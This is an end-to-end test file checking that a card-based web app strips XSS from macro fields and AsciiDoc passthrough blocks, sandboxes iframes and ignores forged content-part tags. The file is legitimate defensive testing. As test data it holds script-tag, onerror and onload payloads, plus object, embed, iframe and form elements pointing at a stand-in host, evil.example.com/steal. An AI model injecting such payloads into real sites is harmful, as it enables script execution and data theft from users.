// SPDX-FileCopyrightText: Cyberismo Ltd and contributors
// SPDX-License-Identifier: AGPL-3.0-only

import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { type APIRequestContext, type Page } from '@playwright/test';
import { test as base, expect } from '../fixtures.js';
import { editPage } from '../helpers.js';

const createPageCard = async (page: Page) => {
  await page.getByTestId('createNewButton').click();
  await page
    .locator('.templateCard')
    .getByText('Page', { exact: true })
    .click();
  await page.getByTestId('confirmCreateButton').click();
  await expect(
    page
      .getByRole('presentation')
      .filter({ hasText: 'Card created successfully' }),
  ).toBeVisible();
  await page.getByTestId('notificationClose').first().click();
  await expect(
    page
      .getByRole('presentation')
      .filter({ hasText: 'Card created successfully' }),
  ).toHaveCount(0);
};

const patchCardContent = async (
  page: Page,
  request: APIRequestContext,
  content: string,
) => {
  const url = page.url();
  const cardKey = url.split('/cards/')[1];
  const projectPrefix = url.split('/workspaces/')[1].split('/')[0];
  const res = await request.put(
    `/api/workspaces/${projectPrefix}/cards/${cardKey}/content`,
    {
      data: { content },
    },
  );
  if (!res.ok()) throw new Error(`PUT failed: ${res.status()}`);
  await page.goto(`/workspaces/${projectPrefix}/cards/${cardKey}`);
};

const scoreCardContent = (overrides: {
  title?: string;
  value?: number;
  unit?: string;
  legend?: string;
}) => {
  const {
    title = 'Safe title',
    value = 30,
    unit = '%',
    legend = 'Safe legend',
  } = overrides;
  return `{{#scoreCard}}"title": "${title}","value": ${value},"unit": "${unit}","legend": "${legend}"{{/scoreCard}}`;
};

const percentageContent = (overrides: {
  title?: string;
  value?: number;
  legend?: string;
  colour?: string;
}) => {
  const {
    title = 'Safe title',
    value = 50,
    legend = 'Safe legend',
    colour = 'blue',
  } = overrides;
  return `{{#percentage}}"title": "${title}","value": ${value},"legend": "${legend}","colour": "${colour}"{{/percentage}}`;
};

const passthroughContent = (html: string) => `++++\n${html}\n++++`;

// Every "this was stripped" assertion here is a count of zero, which an empty
// .doc satisfies just as well as a sanitized one. Assert something the card
// does render first, so the negative assertions run against loaded content.
base.describe('XSS Prevention', () => {
  base.beforeAll(async ({ resetProject }) => {
    await resetProject();
  });

  base.beforeEach(async ({ page }) => {
    page.on('dialog', (d) => {
      throw new Error(`XSS: dialog opened (${d.type()}: ${d.message()})`);
    });
    await page.goto('/');
  });

  base.describe('ScoreCard macro', () => {
    base('sanitizes script tag in title', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        scoreCardContent({ title: '<script>alert(1)</script>' }),
      );
      await expect(page.locator('.doc .card')).toHaveCount(1);
      await expect(page.locator('.doc script')).toHaveCount(0);
    });

    base('sanitizes img onerror in title', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        scoreCardContent({ title: '<img src=x onerror=alert(1)>' }),
      );
      await expect(page.locator('.doc .card')).toHaveCount(1);
      await expect(page.locator('.doc [onerror]')).toHaveCount(0);
    });

    base('sanitizes script tag in unit', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        scoreCardContent({ unit: '<script>alert(1)</script>' }),
      );
      await expect(page.locator('.doc').getByText('Safe title')).toBeVisible();
      await expect(page.locator('.doc').getByText('Safe legend')).toBeVisible();
      await expect(page.locator('.doc script')).toHaveCount(0);
    });

    base('sanitizes script tag in legend', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        scoreCardContent({ legend: '<script>alert(1)</script>' }),
      );
      await expect(page.locator('.doc').getByText('Safe title')).toBeVisible();
      await expect(page.locator('.doc script')).toHaveCount(0);
    });
  });

  base.describe('Percentage macro', () => {
    base('sanitizes script tag in title', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        percentageContent({ title: '<script>alert(1)</script>' }),
      );
      await expect(page.locator('.doc svg')).toHaveCount(1);
      await expect(page.locator('.doc').getByText('Safe legend')).toBeVisible();
      await expect(page.locator('.doc script')).toHaveCount(0);
    });

    base('sanitizes script tag in legend', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        percentageContent({ legend: '<script>alert(1)</script>' }),
      );
      await expect(page.locator('.doc svg')).toHaveCount(1);
      await expect(
        page
          .locator('.doc')
          .getByText('Safe title')
          .filter({ visible: true })
          .first(),
      ).toBeVisible();
      await expect(page.locator('.doc script')).toHaveCount(0);
    });
  });

  base.describe('Content-level XSS via AsciiDoc passthrough', () => {
    base(
      'sanitizes script tag in passthrough block',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent('<script>alert("xss")</script><p>Safe</p>'),
        );
        await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
        await expect(page.locator('.doc script')).toHaveCount(0);
      },
    );

    base(
      'sanitizes event handler in passthrough block',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent('<div onmouseover="alert(1)">Hover</div>'),
        );
        await expect(page.locator('.doc').getByText('Hover')).toBeVisible();
        await expect(page.locator('.doc [onmouseover]')).toHaveCount(0);
      },
    );

    base(
      'sanitizes SVG onload in passthrough block',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent('<svg onload="alert(1)"><circle r="40"/></svg>'),
        );
        await expect(page.locator('.doc svg')).toHaveCount(1);
        await expect(page.locator('.doc [onload]')).toHaveCount(0);
      },
    );

    base('sandboxes iframe in passthrough block', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        passthroughContent(
          '<iframe src="https://evil.example.com"></iframe><p>Safe</p>',
        ),
      );
      const iframe = page.locator('.doc iframe');
      await expect(iframe).toHaveCount(1);
      await expect(iframe).toHaveAttribute(
        'sandbox',
        'allow-scripts allow-same-origin',
      );
      await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
    });

    base(
      'strips object tag in passthrough block',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent(
            '<object data="https://evil.example.com/mal.swf"></object><p>Safe</p>',
          ),
        );
        await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
        await expect(page.locator('.doc object')).toHaveCount(0);
      },
    );

    base('strips embed tag in passthrough block', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        passthroughContent(
          '<embed src="https://evil.example.com/mal.swf"><p>Safe</p>',
        ),
      );
      await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
      await expect(page.locator('.doc embed')).toHaveCount(0);
    });

    base(
      'strips form action in passthrough block',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent(
            '<form action="https://evil.example.com/steal"><input value="data"></form><p>Safe</p>',
          ),
        );
        await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
        await expect(page.locator('.doc form')).toHaveCount(0);
        await expect(page.locator('.doc input')).toHaveCount(0);
      },
    );
  });

  base.describe('Allowed HTML elements via passthrough', () => {
    base('renders details/summary elements', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        passthroughContent(
          '<details><summary>Toggle title</summary><p>Hidden content</p></details>',
        ),
      );
      await expect(page.locator('.doc details')).toHaveCount(1);
      const summary = page.locator('.doc summary');
      await expect(summary).toHaveCount(1);
      await expect(summary).toContainText('Toggle title');
      await page.locator('.doc details summary').click();
      await expect(
        page.locator('.doc details').getByText('Hidden content'),
      ).toBeVisible();
    });

    base('renders video element', async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(
        page,
        request,
        passthroughContent(
          '<video controls><source src="test.mp4" type="video/mp4"></video>',
        ),
      );
      const video = page.locator('.doc video');
      await expect(video).toHaveCount(1);
      await expect(video).toHaveAttribute('controls', '');
      const source = page.locator('.doc video source');
      await expect(source).toHaveCount(1);
      await expect(source).toHaveAttribute('src', 'test.mp4');
    });

    base(
      'renders iframe with forced sandbox attribute',
      async ({ page, request }) => {
        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent(
            '<iframe src="https://www.youtube.com/embed/test" allowfullscreen></iframe>',
          ),
        );
        const iframe = page.locator('.doc iframe');
        await expect(iframe).toHaveCount(1);
        await expect(iframe).toHaveAttribute(
          'src',
          'https://www.youtube.com/embed/test',
        );
        await expect(iframe).toHaveAttribute(
          'sandbox',
          'allow-scripts allow-same-origin',
        );
      },
    );
  });

  base.describe('Content-Security-Policy for iframes', () => {
    base('serves a frame-src CSP meta tag', async ({ page }) => {
      await createPageCard(page);
      const csp = page.locator('meta[http-equiv="Content-Security-Policy"]');
      await expect(csp).toHaveAttribute(
        'content',
        'frame-src https://www.youtube.com https://www.youtube-nocookie.com https://player.vimeo.com',
      );
    });

    base(
      'blocks an iframe whose src is not on the frame-src allowlist',
      async ({ page, request }) => {
        const violations: string[] = [];
        await page.exposeFunction(
          '__reportCspViolation',
          (directive: string) => {
            violations.push(directive);
          },
        );
        await page.addInitScript(() => {
          document.addEventListener('securitypolicyviolation', (e) => {
            (
              window as unknown as {
                __reportCspViolation: (directive: string) => void;
              }
            ).__reportCspViolation(e.violatedDirective);
          });
        });

        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent(
            '<iframe src="https://evil.example.com"></iframe><p>Safe</p>',
          ),
        );

        await expect.poll(() => violations).toContain('frame-src');
        await expect(page.locator('.doc').getByText('Safe')).toBeVisible();
      },
    );

    base(
      'does not block an allowed youtube iframe embed',
      async ({ page, request }) => {
        const violations: string[] = [];
        await page.exposeFunction(
          '__reportCspViolation',
          (directive: string) => {
            violations.push(directive);
          },
        );
        await page.addInitScript(() => {
          document.addEventListener('securitypolicyviolation', (e) => {
            (
              window as unknown as {
                __reportCspViolation: (directive: string) => void;
              }
            ).__reportCspViolation(e.violatedDirective);
          });
        });

        await createPageCard(page);
        await patchCardContent(
          page,
          request,
          passthroughContent(
            '<iframe src="https://www.youtube.com/embed/test" allowfullscreen></iframe>',
          ),
        );

        const iframe = page.locator('.doc iframe');
        await expect(iframe).toHaveCount(1);
        await expect(iframe).toHaveAttribute(
          'src',
          'https://www.youtube.com/embed/test',
        );
        expect(violations).toEqual([]);
      },
    );
  });
});

// Interactive macros render only from the parts the server sent with the
// content; hand-written macro markup next to them activates nothing.
const forged = (n: number) =>
  Buffer.from(
    JSON.stringify({
      buttonLabel: `FORGED-${n}`,
      template: 'bat/templates/page',
    }),
  ).toString('base64');
const inlineField = '{{#field}}"field": "title", "display": "inline"{{/field}}';

const PARTS_CONTENT = [
  '{{#createCards}}"template": "bat/templates/page", "buttonLabel": "Genuine"{{/createCards}}',
  `Title: ${inlineField} end.`,
  // A made-up reference, an old tag and a forged tag around a genuine field.
  `cyberismo-part::${'0'.repeat(64)}[]`,
  `pass:[<create-cards options="${forged(1)}"></create-cards>]`,
  `Merge pass:[<create-cards options="${forged(2)}" ]${inlineField}pass:[>] end.`,
].join('\n\n');

const expectOnlyGenuineParts = async (page: Page) => {
  const doc = page.locator('.doc');
  await expect(doc.getByRole('button', { name: 'Genuine' })).toBeVisible();
  await expect(doc.locator('[data-cy="fieldMacro"]')).toHaveCount(1);
  await expect(doc.getByText(/FORGED/)).toHaveCount(0);
  await expect(doc.locator('create-cards, cyberismo-part')).toHaveCount(0);
};

base.describe('Content parts', () => {
  base.beforeAll(async ({ resetProject }) => {
    await resetProject();
  });

  base.beforeEach(async ({ page }) => {
    page.on('dialog', (d) => {
      throw new Error(`XSS: dialog opened (${d.type()}: ${d.message()})`);
    });
    await page.goto('/');
  });

  base(
    'only the parts the server sent render, in the view and the inline preview',
    async ({ page, request }) => {
      await createPageCard(page);
      await patchCardContent(page, request, PARTS_CONTENT);

      await expectOnlyGenuineParts(page);

      await editPage(page);
      await page.getByTestId('contentPreviewButton').click();
      await expect(page.locator('.cm-editor')).toHaveCount(0);
      await expectOnlyGenuineParts(page);
    },
  );

  base(
    "only the parts the server sent render in the template card editor's Preview",
    async ({ page }) => {
      const { localTemplateCardKey } = JSON.parse(
        readFileSync(
          join(import.meta.dirname, '..', 'assets', 'e2e-keys.json'),
          'utf8',
        ),
      ) as { localTemplateCardKey: string };
      await expect(page).toHaveURL(/\/workspaces\//);
      const prefix = page.url().split('/workspaces/')[1].split('/')[0];
      await page.goto(`/configuration/${prefix}/cards/${localTemplateCardKey}`);

      // Unsaved content: the Preview parses the draft.
      await page.locator('.cm-content').fill(PARTS_CONTENT);
      await page.getByTestId('previewTab').click();
      await expectOnlyGenuineParts(page);
    },
  );
});
